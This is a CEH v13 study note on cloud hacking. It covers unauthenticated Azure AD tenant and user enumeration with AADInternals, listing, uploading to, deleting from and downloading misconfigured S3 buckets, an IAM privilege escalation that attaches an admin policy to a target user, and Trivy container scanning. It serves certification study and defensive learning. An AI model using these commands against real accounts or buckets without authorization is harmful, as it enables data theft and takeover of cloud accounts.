---
tags:
  - CEH-v13
  - cloud-computing
  - AWS
  - Azure
  - S3-buckets
  - IAM
  - privilege-escalation
  - AADInternals
  - AWS-CLI
  - Docker
  - Trivy
  - container-security
  - cloud-hacking
  - azure-ad
aliases:
  - Cloud Computing Hacking
  - Module 19
  - AWS S3 Exploitation
  - IAM Privilege Escalation
date: 2026-06-25
---

# Cloud Computing — Module 19

## Overview

### Cloud Service Models

| Model | Description | Provider Controls | Customer Controls | Examples |
|---|---|---|---|---|
| **IaaS** | Infrastructure as a Service | Physical hardware, hypervisor, network | OS, middleware, apps, data | AWS EC2, Azure VMs, GCP Compute |
| **PaaS** | Platform as a Service | IaaS + OS + middleware | Apps, data | AWS Elastic Beanstalk, Azure App Service, Google App Engine |
| **SaaS** | Software as a Service | Everything | Data input only | Google Workspace, Office 365, Salesforce |

### Cloud Deployment Models

| Model | Description |
|---|---|
| **Public** | Shared infrastructure; owned and operated by CSP (AWS, Azure, GCP) |
| **Private** | Dedicated infrastructure for one organization; on-premises or hosted |
| **Hybrid** | Combination of public and private; data/apps move between them |
| **Community** | Shared by organizations with common concerns (compliance, industry) |

### Cloud Attack Surface

| Target | Attack |
|---|---|
| **Storage (S3/Blob)** | Misconfigured public buckets → data exposure, unauthorized upload/delete |
| **IAM** | Overpermissive policies → privilege escalation to admin |
| **Identity (Azure AD)** | User enumeration, credential stuffing, token theft |
| **Compute** | Vulnerable container images, unpatched VMs, exposed metadata service |
| **Network** | Security group misconfigs, exposed management ports |
| **Serverless** | Function injection, event data manipulation |

---

## Phase 1: Azure Active Directory Reconnaissance

### Azure AD Structure

| Component | Description |
|---|---|
| **Tenant** | Dedicated Azure AD instance for an organization |
| **Tenant ID** | Globally unique GUID identifying a tenant |
| **Domain** | Verified domain(s) associated with tenant (e.g., `company.com`) |
| **User Principal Name (UPN)** | User identifier in format `user@domain.com` |

### AADInternals — Azure AD Auditing Tool

**AADInternals** is a PowerShell module for auditing and attacking Azure Active Directory. Capabilities:
- Tenant and domain reconnaissance (as outsider — no auth required)
- User enumeration
- Credential extraction
- Token manipulation
- Privilege escalation

#### Setup

```powershell
# Install the module
Install-Module AADInternals

# Import into session
Import-Module AADInternals
```

#### Reconnaissance as Outsider (Unauthenticated)

```powershell
# Full tenant recon — brand, name, ID, verified domains, DNS/MX/SPF/DKIM/DMARC
Invoke-AADIntReconAsOutsider -DomainName eccouncil.org | Format-Table
```

**Output reveals:**
- Tenant name and brand
- Tenant ID
- All verified domains in the tenant
- DNS records (MX, SPF, DMARC, DKIM)
- Authentication type

```powershell
# Enumerate a single user — check if Azure AD account exists
Invoke-AADIntUserEnumerationAsOutsider -UserName user@eccouncil.org
```

**Output:** `Exists: True` (account exists) or `Exists: False` (not found)

```powershell
# Bulk user enumeration from a list
Get-Content .\users.txt | Invoke-AADIntUserEnumerationAsOutsider -Method Normal
```

```powershell
# Get login information for a domain
Get-AADIntLoginInformation -Domain eccouncil.org

# Get login information for a specific user
Get-AADIntLoginInformation -UserName user@eccouncil.org
```

```powershell
# Get Tenant ID for a domain
Get-AADIntTenantID -Domain eccouncil.org

# List ALL domains registered to a tenant
Get-AADIntTenantDomains -Domain eccouncil.org
```

### AADInternals Command Reference

| Command | Purpose | Auth Required |
|---|---|---|
| `Invoke-AADIntReconAsOutsider` | Full tenant recon — DNS, MX, SPF, DKIM, domains | ❌ None |
| `Invoke-AADIntUserEnumerationAsOutsider` | Check if user account exists | ❌ None |
| `Get-AADIntLoginInformation` | Domain/user login config | ❌ None |
| `Get-AADIntTenantID` | Tenant GUID | ❌ None |
| `Get-AADIntTenantDomains` | All domains in tenant | ❌ None |

> [!important] Exam Tip
> AADInternals reconnaissance as outsider requires **no authentication** — completely passive from an Azure perspective. The `Exists` field returns **True** if the user account exists in Azure AD. This is a user enumeration technique that can fuel credential stuffing.

---

## Phase 2: AWS S3 Bucket Exploitation

### S3 Bucket Overview

**Amazon S3 (Simple Storage Service)** stores objects in named containers called **buckets**. Buckets are publicly accessible if misconfigured — a critical and extremely common cloud vulnerability.

**S3 URL formats:**
- `https://[bucket-name].s3.amazonaws.com`
- `https://s3.amazonaws.com/[bucket-name]`

### S3 Bucket Enumeration Techniques

| Technique | Method |
|---|---|
| **HTML Source Inspection** | Look for S3 URLs in page source, JS files, API responses |
| **Brute-force URL** | Use Burp Suite or tools to guess bucket names based on company name |
| **Subdomain Discovery** | Find `[company]-backup.s3.amazonaws.com` via tools like Findsubdomains, Robtex |
| **Reverse IP Search** | Bing: `ip:[IP]` to find associated S3 bucket domains |
| **Google Dorks** | `site:s3.amazonaws.com "company-name"` |
| **AWS CLI** | `aws s3 ls s3://[bucket]` — confirms bucket existence and lists contents |
| **S3Scanner / BucketFinder** | Automated tools for bulk S3 bucket enumeration |

### AWS CLI Setup and Configuration

```bash
# Install AWS CLI
pip3 install awscli

# Configure with credentials
aws configure
# Prompts for:
# AWS Access Key ID: [from IAM → Security credentials → Create access key]
# AWS Secret Access Key: [from same page]
# Default region name: eu-west-1 (or your region)
# Default output format: [leave blank for json]
```

**Getting AWS credentials:**
1. AWS Console → Account menu → **Security credentials**
2. Scroll to **Access Keys** section
3. Click **Create Access Key**
4. Copy Access Key ID and Secret Access Key

### AWS S3 CLI Commands

```bash
# List contents of an S3 bucket
aws s3 ls s3://[bucket-name]

# List with details (size, date)
aws s3 ls s3://[bucket-name] --recursive --human-readable --summarize

# Upload/move a file to bucket
aws s3 mv localfile.txt s3://[bucket-name]

# Copy file to bucket (keeps local copy)
aws s3 cp localfile.txt s3://[bucket-name]

# Delete a file from bucket
aws s3 rm s3://[bucket-name]/filename.txt

# Download entire bucket
aws s3 sync s3://[bucket-name] /local/path/

# Check if bucket is public (no auth needed)
aws s3 ls s3://[bucket-name] --no-sign-request

# Create a new bucket
aws s3 mb s3://[new-bucket-name]
```

### S3 Bucket Attack Scenario

```bash
# Step 1: List bucket contents
aws s3 ls s3://certifiedhacker003

# Step 2: Create malicious file
echo "You have been hacked" >> Hack.txt

# Step 3: Upload to misconfigured bucket
aws s3 mv Hack.txt s3://certifiedhacker003

# Step 4: Verify upload
aws s3 ls s3://certifiedhacker003

# Step 5: Clean up (or leave for persistence)
aws s3 rm s3://certifiedhacker003/Hack.txt
```

### Impact of Open S3 Buckets

- Exfiltrate stored data (PII, credentials, source code, backups)
- Upload malicious files (replace JS files to inject malware for site visitors)
- Delete business-critical data
- Modify configuration files
- Ransomware-style data theft/destruction

> [!warning] Real-World Impact
> Open S3 buckets have caused some of the largest data breaches in history (Capital One, GoDaddy, Twitch). Misconfigured public-read + public-write access = full data compromise.

---

## Phase 3: AWS IAM Privilege Escalation

### IAM Concepts

**AWS IAM (Identity and Access Management)** controls who (authentication) can do what (authorization) in AWS.

| Component | Description |
|---|---|
| **User** | Individual identity with credentials (access key, console password) |
| **Group** | Collection of users sharing permissions |
| **Role** | Assumable identity for services or cross-account access |
| **Policy** | JSON document defining permissions (Allow/Deny actions on resources) |

### Policy Types

| Type | Description |
|---|---|
| **AWS Managed** | Pre-built policies by AWS (`AdministratorAccess`, `ReadOnlyAccess`) |
| **Customer Managed** | Custom policies created in your account — most flexible |
| **Inline** | Directly embedded in a user/group/role — not reusable |
| **Resource-based** | Attached to AWS resources (S3 bucket policy, SQS, etc.) |

### Dangerous IAM Permissions (Privilege Escalation Paths)

| Permission | Why Dangerous |
|---|---|
| `iam:AttachUserPolicy` | Attach any policy (including `AdministratorAccess`) to any user |
| `iam:CreatePolicyVersion` | Create a new version of a policy with elevated permissions |
| `iam:SetDefaultPolicyVersion` | Roll back to a more permissive policy version |
| `sts:AssumeRole` | Assume any role in the account — including admin roles |
| `iam:PassRole` | Pass a role to an AWS service (can escalate via Lambda, EC2 etc.) |
| `iam:ListRoles` | Enumerate available roles for assumption |
| `iam:CreateLoginProfile` | Create console password for any user |

### AdministratorAccess Policy JSON

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Action": "*",
      "Resource": "*"
    }
  ]
}
```

`Action: "*"` + `Resource: "*"` = **unrestricted access to all AWS services and resources**.

### IAM Privilege Escalation Workflow

```bash
# Step 1: Create the administrator policy document
vim user-policy.json
# Paste the AdministratorAccess JSON above

# Step 2: Create the policy in AWS
aws iam create-policy \
  --policy-name user-policy \
  --policy-document file://user-policy.json

# Output includes: PolicyName, PolicyId, Arn
# Note the ARN: arn:aws:iam::[AccountID]:policy/user-policy

# Step 3: Attach policy to target user
aws iam attach-user-policy \
  --user-name [TargetUsername] \
  --policy-arn arn:aws:iam::[AccountID]:policy/user-policy

# Step 4: Verify attachment
aws iam list-attached-user-policies --user-name [TargetUsername]

# Step 5: Use escalated privileges
aws iam list-users          # List all IAM users
aws s3api list-buckets --query "Buckets[].Name"   # List all S3 buckets
```

### AWS IAM CLI Reference

| Command | Purpose |
|---|---|
| `aws iam list-users` | List all IAM users in account |
| `aws iam list-user-policies --user-name [user]` | List inline user policies |
| `aws iam list-attached-user-policies --user-name [user]` | List managed policies attached to user |
| `aws iam list-role-policies --role-name [role]` | List inline role policies |
| `aws iam list-group-policies --group-name [group]` | List inline group policies |
| `aws iam create-policy --policy-name X --policy-document file://X.json` | Create new managed policy |
| `aws iam attach-user-policy --user-name X --policy-arn [ARN]` | Attach policy to user |
| `aws iam create-user --user-name [user]` | Create a new IAM user |
| `aws s3api list-buckets --query "Buckets[].Name"` | List all S3 bucket names |

> [!important] Exam Tip
> **Horizontal privilege escalation** = access resources of another user with similar permissions. **Vertical privilege escalation** = gain admin/higher permissions than authorized. In AWS IAM context, `iam:AttachUserPolicy` with `Action:*` = vertical escalation to full admin. The command to list all user policies: `aws iam list-user-policies`.

---

## Phase 4: Docker Image Vulnerability Assessment

### Docker and Container Concepts

| Term | Definition |
|---|---|
| **Docker Image** | Read-only template containing app code, runtime, libraries, dependencies |
| **Container** | Running instance of an image — isolated process environment |
| **Dockerfile** | Instructions for building an image |
| **Docker Hub** | Public registry for Docker images |
| **Layer** | Each Dockerfile instruction creates a layer — images share base layers |
| **Registry** | Storage and distribution system for Docker images |

### Container Security Risks

- **Vulnerable base images** — using old/unpatched OS/runtime layers
- **Hardcoded secrets** — credentials baked into image layers
- **Overprivileged containers** — running as root, excessive Linux capabilities
- **Exposed ports** — unnecessary network exposure from container
- **Insecure Dockerfile** — COPY of sensitive files, dangerous RUN commands

### Trivy — Container Security Scanner

**Trivy** is an open-source vulnerability and misconfiguration scanner. Supports:
- Container images (Docker Hub, ECR, GCR, etc.)
- Filesystems
- Git repositories
- Infrastructure as Code (Terraform, CloudFormation, Helm)
- Kubernetes clusters
- AWS environments

**Detects:**
- OS package vulnerabilities (with CVEs)
- Application library vulnerabilities (npm, pip, gems, Maven, etc.)
- Secrets and sensitive files
- IaC misconfigurations

### Trivy Commands

```bash
# Scan a Docker image
trivy image [image:tag]

# Scan specific severity only
trivy image --severity HIGH,CRITICAL nginx:1.19.6

# Scan with output format
trivy image --format json -o results.json nginx:1.19.6

# Scan a local Dockerfile
trivy config ./Dockerfile

# Scan a filesystem
trivy fs /path/to/project

# Scan a Git repository
trivy repo https://github.com/user/repo

# Quiet mode (only show findings)
trivy image --quiet nginx:1.19.6
```

### Severity Levels in Trivy (and CVE scanners generally)

| Severity | CVSS Score Range | Action |
|---|---|---|
| **CRITICAL** | 9.0 – 10.0 | Immediate patching required |
| **HIGH** | 7.0 – 8.9 | Patch urgently |
| **MEDIUM** | 4.0 – 6.9 | Patch in scheduled cycle |
| **LOW** | 0.1 – 3.9 | Monitor and patch when convenient |
| **UNKNOWN** | N/A | Insufficient information to score |

### Trivy Lab Results

| Image | Vulnerabilities Found | Security Status |
|---|---|---|
| `ubuntu` (latest) | **0** | Secure — up to date |
| `nginx:1.19.6` | **401** | Highly vulnerable — outdated image |

### Docker Pull + Trivy Scan Workflow

```bash
# Pull and scan a secure image
docker pull ubuntu
trivy image ubuntu
# Result: Total: 0 (CRITICAL: 0, HIGH: 0, ...)

# Pull and scan a vulnerable image
docker pull nginx:1.19.6
trivy image nginx:1.19.6
# Result: Total: 401 (CRITICAL: X, HIGH: X, MEDIUM: X, LOW: X)
# Includes: CVE IDs, package names, installed version, fixed version
```

---

## Cloud Security Concepts for CEH

### Shared Responsibility Model

| Layer | IaaS Responsibility | SaaS Responsibility |
|---|---|---|
| Physical | CSP | CSP |
| Network | CSP | CSP |
| OS | **Customer** | CSP |
| Application | **Customer** | CSP |
| Data | **Customer** | **Customer** |

**Key principle:** The customer is ALWAYS responsible for their data regardless of service model.

### Cloud Attack Vectors Summary

| Vector | Attack |
|---|---|
| **Misconfigured S3 buckets** | Public read/write → data theft, malicious upload |
| **Overpermissive IAM** | `iam:AttachUserPolicy` → admin escalation |
| **Azure AD user enum** | `Invoke-AADIntUserEnumerationAsOutsider` → credential stuffing |
| **Exposed metadata service** | `http://169.254.169.254/` → IAM role credentials on EC2 |
| **Container vulnerabilities** | Outdated base images (nginx 1.19.6 = 401 CVEs) |
| **Insecure API keys** | Hardcoded in source code, Docker layers, S3 objects |

---

## Exam Cheatsheet

### AADInternals PowerShell Commands

| Command | Purpose | Auth |
|---|---|---|
| `Invoke-AADIntReconAsOutsider -DomainName X` | Tenant info — name, ID, DNS, SPF, DKIM | None |
| `Invoke-AADIntUserEnumerationAsOutsider -UserName X` | Check if user exists → Exists: **True/False** | None |
| `Get-AADIntLoginInformation -Domain X` | Login config for domain | None |
| `Get-AADIntTenantID -Domain X` | Tenant GUID | None |
| `Get-AADIntTenantDomains -Domain X` | All domains in tenant | None |

### AWS S3 Commands

| Command | Purpose |
|---|---|
| `aws s3 ls s3://[bucket]` | **List contents** of S3 bucket |
| `aws s3 mv file.txt s3://[bucket]` | Upload and remove local file |
| `aws s3 cp file.txt s3://[bucket]` | Upload, keep local copy |
| `aws s3 rm s3://[bucket]/file.txt` | Delete file from bucket |
| `aws s3 sync s3://[bucket] /local/` | Download entire bucket |
| `aws s3 ls s3://[bucket] --no-sign-request` | Access public bucket without credentials |

### AWS IAM Commands

| Command | Purpose |
|---|---|
| `aws iam list-users` | List all IAM users |
| `aws iam list-user-policies --user-name X` | List inline policies on user |
| `aws iam list-attached-user-policies --user-name X` | List managed policies on user |
| `aws iam list-role-policies --role-name X` | List inline role policies |
| `aws iam list-group-policies --group-name X` | List inline group policies |
| `aws iam create-policy --policy-name X --policy-document file://X.json` | Create policy |
| `aws iam attach-user-policy --user-name X --policy-arn [ARN]` | Attach policy to user |
| `aws iam create-user --user-name X` | Create IAM user |
| `aws s3api list-buckets --query "Buckets[].Name"` | List all S3 buckets |

### Trivy Commands

| Command | Purpose |
|---|---|
| `trivy image [image:tag]` | Scan Docker image for CVEs |
| `trivy image --severity HIGH,CRITICAL [image]` | Filter by severity |
| `trivy fs /path/` | Scan filesystem |
| `trivy config ./Dockerfile` | Scan IaC/Dockerfile |

### Key Distinctions for CEH MCQs

| Question | Answer |
|---|---|
| AADInternals user exists field | **Exists: True** |
| AADInternals recon auth required | **None** — works as outsider |
| List S3 bucket contents command | `aws s3 ls s3://[bucket]` |
| AdministratorAccess policy syntax | `Effect:Allow, Action:*, Resource:*` |
| List all user policies command | `aws iam list-user-policies` |
| Dangerous permission for priv esc | `iam:AttachUserPolicy` |
| Horizontal vs Vertical priv esc | Horizontal = same level user; Vertical = admin/higher level |
| Trivy ubuntu scan result | **0 vulnerabilities** |
| Trivy nginx:1.19.6 scan result | **401 vulnerabilities** |
| Cloud service model — OS managed by customer | **IaaS** |
| Customer always responsible for | **Data** (all models) |
| S3 bucket URL format | `[bucket].s3.amazonaws.com` |
| AWS configure region in lab | `eu-west-1` |
| Trivy severity levels (high to low) | CRITICAL → HIGH → MEDIUM → LOW → UNKNOWN |
